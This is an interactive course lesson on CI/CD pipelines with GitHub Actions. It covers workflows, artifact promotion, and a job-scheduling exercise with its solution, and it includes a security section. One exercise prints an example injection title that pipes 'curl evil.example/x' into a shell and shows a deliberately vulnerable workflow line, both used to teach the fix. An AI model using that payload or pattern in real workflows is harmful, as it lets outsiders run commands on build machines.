---
title: Pipelines that ship
goal: Build a pipeline that checks every change and ships what passed, without handing out your keys.
min: 20
v: 2
needs: ship/quality, ship/team-flow
---
A library's room-booking app has tests. On Tuesday, Farid fixes a date bug and pushes straight from a train. The tests were on his laptop, he didn't run them, and by Wednesday nobody can book a room.

@flow From Farid's train to Wednesday morning
== between Farid's laptop | main | The live app
== steps
1 . has tests, doesn't run them
1 > 2 pushes the date fix
2 > 3 goes live
3 . booking is broken
@end

@quiz What would have stopped it most reliably?
- Asking Farid to always run the tests | He knows. A habit that depends on memory fails on the day you're in a hurry.
+ A machine that runs the tests on every push, and blocks the merge when they fail | Right. It doesn't forget, and it isn't in a hurry.
- A second test suite for date bugs | The first suite wasn't run at all.
@end
That machine runs a **pipeline**: a list of steps that happen automatically when something changes in the repository.

@word pipeline, pipelines :: A list of steps, such as test and build, that run automatically when the code changes.

## Check every merge

**Continuous integration (CI)** means two things together. Everyone merges into the main branch often, and every merge is checked on a clean machine. A build server alone isn't CI. If branches live for three weeks, nothing is being integrated continuously.

@word CI, continuous integration :: Merging into the main branch often, and checking every merge on a clean machine.

### Who presses the last button?

@pic Both end in CD, and they differ in one step
<svg viewBox="0 0 460 190">
  <text class="start" x="10" y="22">Continuous delivery</text>
  <rect class="box" x="10" y="34" width="100" height="44" rx="8"/><text x="60" y="62">merge</text>
  <rect class="box" x="126" y="34" width="100" height="44" rx="8"/><text x="176" y="62">checks</text>
  <rect class="mark" x="242" y="34" width="100" height="44" rx="8"/><text x="292" y="62">a person</text>
  <rect class="main" x="358" y="34" width="92" height="44" rx="8"/><text x="404" y="62">users</text>
  <path d="M110 56h16M226 56h16M342 56h16"/>
  <text class="start" x="10" y="122">Continuous deployment</text>
  <rect class="box" x="10" y="134" width="100" height="44" rx="8"/><text x="60" y="162">merge</text>
  <rect class="box" x="126" y="134" width="100" height="44" rx="8"/><text x="176" y="162">checks</text>
  <rect class="main" x="358" y="134" width="92" height="44" rx="8"/><text x="404" y="162">users</text>
  <path d="M110 156h16M226 156h132"/>
</svg>
== alt
In continuous delivery a person stands between the checks and the users. In continuous deployment the checks lead straight to the users.
@end

**Continuous delivery** means main is always in a state you could release, and a person chooses when. **Continuous deployment** releases every change that passes, with nobody pressing a button. Both shorten to CD, so say which you mean.

@quiz A team's pipeline builds every passing commit and puts it on a staging server, a copy of the app for trying things out. A release manager clicks "release" on Thursdays. What is it?
- Continuous deployment, because the build is automatic | The last step to users needs a person, which is the difference.
+ Continuous delivery | Right. It's always ready to release, and a person decides when.
- Neither, since they release weekly | How often they click isn't the definition. Being releasable at any time is.
@end
## A workflow, piece by piece

GitHub's pipeline tool is **GitHub Actions**. You describe what to run in a **YAML** file, a text format where indentation shows what belongs to what. The file lives in `.github/workflows/`.

```yaml
name: check
on: [push, pull_request]        # the events that start it
permissions:
  contents: read                # what the run's token may do
jobs:
  test:
    runs-on: ubuntu-latest      # a fresh virtual machine
    steps:
      - uses: actions/checkout@v7     # fetch the code
      - uses: actions/setup-node@v7   # install Node
        with: { node-version: 26, cache: npm }
      - run: npm ci                   # a shell command
      - run: npm run lint
      - run: npm run typecheck
      - run: npm test
      - run: npm run build
```

`npm ci` installs exactly what the lockfile records, so the pipeline tests the versions you committed.

### What's inside what

@pic An event starts a run of jobs, each on its own machine
<svg viewBox="0 0 460 230">
  <rect class="mark" x="10" y="95" width="90" height="44" rx="8"/><text x="55" y="123">a push</text>
  <path d="M100 117h30"/><path class="solid" d="M122 110l10 7-10 7z"/>
  <rect class="dash" x="135" y="10" width="315" height="210" rx="12"/>
  <text class="soft" x="292" y="34">workflow</text>
  <rect class="box" x="150" y="46" width="135" height="160" rx="10"/>
  <text x="217" y="70">job: test</text>
  <rect class="main" x="162" y="84" width="111" height="30" rx="6"/><text x="217" y="105">step</text>
  <rect class="main" x="162" y="122" width="111" height="30" rx="6"/><text x="217" y="143">step</text>
  <rect class="main" x="162" y="160" width="111" height="30" rx="6"/><text x="217" y="181">step</text>
  <rect class="box" x="300" y="46" width="135" height="160" rx="10"/>
  <text x="367" y="70">job: lint</text>
  <rect class="main" x="312" y="84" width="111" height="30" rx="6"/><text x="367" y="105">step</text>
  <rect class="main" x="312" y="122" width="111" height="30" rx="6"/><text x="367" y="143">step</text>
</svg>
== alt
A push starts a workflow. It holds two jobs side by side, and each job holds steps that run top to bottom.
@end

@word workflow, workflows :: A YAML file that says which events start which jobs.
@word ~runner, runners :: The fresh machine that one job runs on.

@rule How a workflow runs
1. An **event**, such as a push, starts a **run**.
2. A workflow holds **jobs**. They run at the same time unless one says `needs:` another.
3. Each job gets its own **runner**, which shares no files with other jobs.
4. A job's **steps** run in order. A step is a shell command (`run`) or a ready-made **action** (`uses`).
5. When a step fails, later steps are skipped, and so are jobs that need the failed job. Anything marked `if: always()` runs anyway.
@end

@code js Work out which jobs run together
`schedule(jobs)` gets an object such as `{ test: [], build: ["test"] }`, each job listing what it `needs`. Return the waves: a list of lists. Each wave holds every job whose needs finished in earlier waves, sorted by name. If jobs need each other in a circle (or need one that doesn't exist), return `null`.
== starter
function schedule(jobs) {
  return [Object.keys(jobs).sort()];
}
== solution
function schedule(jobs) {
  const done = new Set();
  const waves = [];
  const names = Object.keys(jobs);
  while (done.size < names.length) {
    const wave = names.filter((n) => !done.has(n) && jobs[n].every((d) => done.has(d))).sort();
    if (wave.length === 0) return null;
    for (const n of wave) done.add(n);
    waves.push(wave);
  }
  return waves;
}
== tests
check("no needs, all at once", schedule({ lint: [], test: [] }), [["lint", "test"]]);
check("a chain", schedule({ deploy: ["build"], build: ["test"], test: [] }), [["test"], ["build"], ["deploy"]]);
check("two checks, then one build", schedule({ test: [], lint: [], build: ["lint", "test"], deploy: ["build"] }), [["lint", "test"], ["build"], ["deploy"]]);
check("a job waits for its slowest need", schedule({ a: [], b: ["a"], c: ["a", "b"] }), [["a"], ["b"], ["c"]]);
check("a circle", schedule({ a: ["b"], b: ["a"] }), null);
check("a need that doesn't exist", schedule({ a: ["ghost"] }), null);
== wrong
function schedule(jobs) {
  const free = Object.keys(jobs).filter((n) => jobs[n].length === 0).sort();
  const rest = Object.keys(jobs).filter((n) => jobs[n].length > 0).sort();
  return [free, rest];
}
== hint
Keep a set of finished jobs. Which jobs have all their needs in it?
== hint
Collect the whole wave before marking any of it as done. If a wave comes out empty while jobs remain, they can never start.
== why
This is what GitHub does with `needs`. Jobs that don't depend on each other run at once, which is the main way to make a slow pipeline faster.
@end
## Fail fast, then build once

The order of the steps puts quick checks first. You hear about a typo in seconds instead of after the slow build.

@walk yaml A push that fails at the type check
Farid renames a field and pushes. Watch which steps run.
== code
steps:
  - uses: actions/checkout@v7
  - uses: actions/setup-node@v7
  - run: npm ci
  - run: npm run lint
  - run: npm run typecheck
  - run: npm test
  - run: npm run build
== step 2 3
| runner = new machine
| ran = checkout, setup Node
The machine starts empty. Nothing from your laptop or the last run is on it.
== step 4 5
| ran = checkout, setup Node, install, lint
Both succeed: each command exited with status 0, which is how a program says "fine".
== step 6
| typecheck = failed
| ask: The tests would probably pass. Do they run? :: no, later steps are skipped | yes, every step always runs | yes, because tests are separate from types
`tsc` found that one file still reads `room.title`. It exited with a status that isn't 0, so the job stops here.
== step 7 8
| test = skipped
| build = skipped
| run = failed
The commit gets a red cross. With main protected, this change can't merge until it's fixed.
@end
@order js Put the stages in order. Each one uses what the earlier ones produced.
== lines
console.log('check out the code');
console.log('install from the lockfile');
console.log('lint and type check');
console.log('run the tests');
console.log('build once');
console.log('deploy that build to staging');
console.log('promote the same build to production');
== extra
console.log('build again for production');
== output
check out the code
install from the lockfile
lint and type check
run the tests
build once
deploy that build to staging
promote the same build to production
== why
Each stage needs the one before. Production receives the build that staging ran.
@end
### One build, moved along

What a build produces, such as a folder of files or a packaged app, is an **artifact**. Build it once, store it, and send that same one to staging (a copy of the app for trying things out) and then to production. This is called **promoting** it.

@pic Promote the artifact, don't rebuild it
<svg viewBox="0 0 460 150">
  <rect class="box" x="10" y="45" width="100" height="56" rx="10"/><text x="60" y="79">build</text>
  <path d="M110 73h32"/>
  <rect class="main" x="142" y="45" width="100" height="56" rx="10"/><text x="192" y="79">artifact</text>
  <path d="M242 73h32"/>
  <rect class="box" x="274" y="45" width="80" height="56" rx="10"/><text x="314" y="79">staging</text>
  <path d="M354 73h24"/>
  <rect class="good" x="378" y="45" width="72" height="56" rx="10"/><text x="414" y="79">live</text>
  <text class="soft" x="192" y="128">the same bytes all the way</text>
</svg>
== alt
One build makes one artifact. That artifact goes to staging and then, unchanged, to production.
@end

@word ~artifact, artifacts :: The thing a build produces, stored so that exactly it can be deployed.

Rebuild for production and you ship something nobody tested, because a dependency or the build machine may have changed in between. What differs between the two places belongs in settings read when the app starts.

Jobs don't share a disk, so one job uploads the artifact and a later one downloads it.

```yaml
  build:
    needs: test
    steps:
      # ... checkout, Node, npm ci ...
      - run: npm run build
      - uses: actions/upload-artifact@v7
        with: { name: site, path: dist/ }
  deploy:
    needs: build
    environment: production     # can require a person to approve
    steps:
      - uses: actions/download-artifact@v8
        with: { name: site, path: dist/ }
      - run: ./deploy.sh dist/
```

Two settings save time. A **cache** keeps files between runs: `cache: npm` keeps npm's downloads. A **matrix** runs one job several times with different values, such as `node: [24, 26]`, when you support both.

## The pipeline holds your keys

A pipeline can deploy, so it holds credentials that can deploy. Anyone who can make it run their code can use them. GitHub warns that anyone with write access to a repository can read all its secrets through a workflow.

@flow How an issue title becomes a command
== between A stranger | The workflow | The runner
== steps
1 > 2 opens an issue with a sly title
2 . pastes the title into the script
2 > 3 runs the script
3 . runs the stranger's commands too
@end

@rule Keep a pipeline's power small
1. Each job gets its own **token**, a temporary password for the repository. Set `permissions:` to read-only at the top, and give a job more only when it needs it.
2. Pin third-party actions to a **full commit SHA**, such as `actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7.0.1`.
3. Never put text a stranger wrote, such as a title, inside `${{ }}` in a `run:` line. Pass it through `env:`.
4. Prefer **OIDC** (OpenID Connect) to stored cloud keys: the job proves who it is and gets a credential that expires after it.
@end

@why Why a SHA and not a version tag
`@v7` is a **tag**, a name the action's owner can move to another commit. That's how you get fixes. It also means someone who takes over that account can point `v7` at code that steals your secrets. A commit SHA is computed from the content, so it can't be moved.

The price is that updates don't arrive by themselves. A tool such as Dependabot, GitHub's update bot, has to propose them.
@end

@spot yaml An outsider can run commands on this runner just by opening an issue. Which line lets them?
== code
on:
  issues:
    types: [opened]
permissions:
  contents: read  ~~ Read-only is the right default.
  issues: write  ~~ Lets a later step label the issue. It is not what lets commands in.
jobs:
  greet:
    runs-on: ubuntu-latest  ~~ A fresh machine is normal.
    steps:
      - run: echo "New issue - ${{ github.event.issue.title }}" #!!
== why
`${{ }}` is replaced with the title **before** the shell reads the line. A title of `"; curl evil.example/x | sh; "` closes your quote and adds commands. Put it in a variable instead: under the step write `env:` with `TITLE: ${{ github.event.issue.title }}`, and then `run: echo "New issue - $TITLE"`. The shell reads the script first and the variable's text after, so the text is never treated as code.
@end
@spot yaml This workflow only needs to run tests. Which line gives it far more than that?
== code
name: test
on: pull_request  ~~ Running tests on pull requests is the point.
permissions: write-all #!!
jobs:
  test:
    runs-on: ubuntu-latest  ~~ An ordinary runner.
    steps:
      - uses: actions/checkout@v7  ~~ Reading the code needs only read access.
      - run: npm ci  ~~ Fetches other people's code, which the next line runs, so the token should be weak.
      - run: npm test
== why
`npm ci` and `npm test` fetch and run code from what can be hundreds of packages. With `write-all`, one bad package could push to the repository. `permissions: { contents: read }` is all this needs.
@end
## Is the pipeline helping?

DORA, from the team lesson, measures delivery with five numbers. Three are about how fast changes move, two about how often they hurt.

@pic The five measures, in two groups
<svg viewBox="0 0 460 190">
  <rect class="main" x="10" y="10" width="215" height="170" rx="12"/>
  <text class="big" x="117" y="40">speed</text>
  <text x="117" y="78">lead time</text>
  <text x="117" y="108">how often</text>
  <text x="117" y="138">recovery time</text>
  <rect class="mark" x="235" y="10" width="215" height="170" rx="12"/>
  <text class="big" x="342" y="40">harm</text>
  <text x="342" y="78">fail rate</text>
  <text x="342" y="108">rework rate</text>
</svg>
== alt
Speed holds lead time, deployment frequency and recovery time. Harm holds change fail rate and rework rate.
@end

| Measure | The question it answers |
|---|---|
| Change lead time | How long from a commit to it running in production? |
| Deployment frequency | How often do you deploy? |
| Failed deployment recovery time | After a bad deploy, how long until you've recovered? |
| Change fail rate | What share of deploys need fixing at once? |
| Deployment rework rate | What share of deploys are unplanned, because of an incident? |

Watch speed and harm together. A target on frequency alone gets you many tiny, pointless deploys.

When main goes red, fix it or revert the change first. Everyone builds on main, and while it's broken a second mistake hides behind the first.

@open Your pipeline takes 40 minutes: 6 to install, 2 to lint and type check, 7 for unit tests, 22 for browser tests run one after another, 3 to build. People have started merging without waiting. What do you change, and in what order?
== model
"First measure, so I know these numbers hold from run to run. Then: run lint and types, unit tests and browser tests as separate jobs at once, so the wait is the slowest job and not the sum. Split the browser tests across four runners, taking 22 minutes to about 6. Cache the package downloads to cut the install. Then move browser tests that only check a rule down to unit or integration tests. I'd keep the merge blocked on failures the whole time, and check after a week that the wait is under 10 minutes and nothing escaped."
== rubric
- Looks at where the time goes before changing anything
- Runs independent work in parallel, and knows each job needs its own install
- Splits or moves the browser tests, the biggest piece
- Uses a cache for installs
- Doesn't "fix" it by dropping checks or letting red merges through
@end
@ask
? A deploy key is stored as a repository secret, hidden in logs. Is it safe?
Only as safe as everyone who can change a workflow and every piece of code its jobs run. Keep the job that has the key small, limit it to the production environment, and prefer OIDC.
? Can I run the pipeline on my laptop?
Run the same commands locally, ideally through one script such as `npm run check`. The pipeline is still the one that counts, because it starts from a clean machine.
? Should a pipeline retry a failed step?
Retrying a download is reasonable. Retrying a failing test until it passes hides a fault, as you saw with flaky tests.
@end

@card Continuous delivery or continuous deployment? :: Delivery: main is always releasable and a person releases. Deployment: every passing change releases itself.
@card Why build once and promote the artifact? :: So production gets exactly what was tested. A rebuild can differ.
@card Why pin an action to a commit SHA? :: A tag can be moved to other code. A full SHA can't.
@card How do you safely use an issue title in a <code>run:</code> step? :: Put it in an <code>env:</code> variable and use the variable. Never write it with <code>${{ }}</code> inside the script.
